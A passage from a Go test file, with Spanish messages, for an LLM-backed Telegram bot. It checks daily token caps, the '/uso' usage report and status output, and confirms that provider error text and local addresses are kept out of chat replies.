	if _, err := a.summarize(httptest.NewRequest("POST", "/", nil), "hola"); err != nil || tgf.last() != "Vale." {
		t.Fatalf("sin tope deja de contestar: %q %v", tgf.last(), err)
	}
	a.handle(ctx, a.tg(c), c, msg(42, "/uso"))
	if got := tgf.last(); !strings.Contains(got, " y 300.000.000 tokens (") {
		t.Fatalf("/uso sin tope: %q", got)
	}
	if _, err := a.store.db.Exec(ctx, `DELETE FROM usage`); err != nil {
		t.Fatal(err)
	}

	s.n, s.usage = 0, llmUsage{PromptTokens: 900, CompletionTokens: 100}
	c.DailyTokens = 2000
	a.config.Store(&c)
	s.play("Vale.", loop, loop, loop, loop)
	a.handle(ctx, a.tg(c), c, msg(42, "hola"))
	if s.n != 2 || !strings.Contains(tgf.last(), "límite de 2.000 tokens") {
		t.Fatalf("%d peticiones: %q", s.n, tgf.last())
	}
	a.handle(ctx, a.tg(c), c, msg(42, "hola"))
	if _, err := a.summarize(httptest.NewRequest("POST", "/", nil), "hola"); err == nil || s.n != 2 {
		t.Fatalf("resumen pasado el tope: %v, %d peticiones", err, s.n)
	}
	a.handle(ctx, a.tg(c), c, msg(42, "/uso"))
	if got := tgf.last(); !strings.Contains(got, "2.000 de 2.000 tokens (1.800 de entrada y 200 de salida)") || !strings.Contains(got, "Este mes: 2.000") {
		t.Fatalf("/uso: %q", got)
	}
	a.writeStatus(ctx, true)
	if b, _ := os.ReadFile(a.statusPath); !strings.Contains(string(b), `"tokens_today": 2000`) || !strings.Contains(string(b), `"today": 2`) {
		t.Fatalf("estado: %s", b)
	}
}

// Lo que diga el proveedor no llega al chat.
func TestProviderErrorNotInChat(t *testing.T) {
	a, tgf, c, _ := scripted(t)
	ctx := context.Background()
	const leak = "secreto-del-proveedor"
	status := 0
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(status)
		w.Write([]byte(`{"error":{"message":"` + leak + `","code":"` + map[bool]string{true: "tool_use_failed"}[status == 400] + `"}}`))
	}))
	c.BaseURL = srv.URL
	for code, want := range map[int]string{401: "no acepta la clave", 422: "ha rechazado la petición (422", 503: "está fallando", 400: "me he liado"} {
		status = code
		a.handle(ctx, a.tg(c), c, msg(42, "hola"))
		if got := tgf.last(); !strings.Contains(got, want) || strings.Contains(got, leak) {
			t.Errorf("%d: %q", code, got)
		}
	}
	srv.Close()
	a.handle(ctx, a.tg(c), c, msg(42, "hola"))
	if got := tgf.last(); !strings.Contains(got, "no responde") || strings.Contains(got, "127.0.0.1") {
		t.Errorf("sin conexión: %q", got)
	}
}
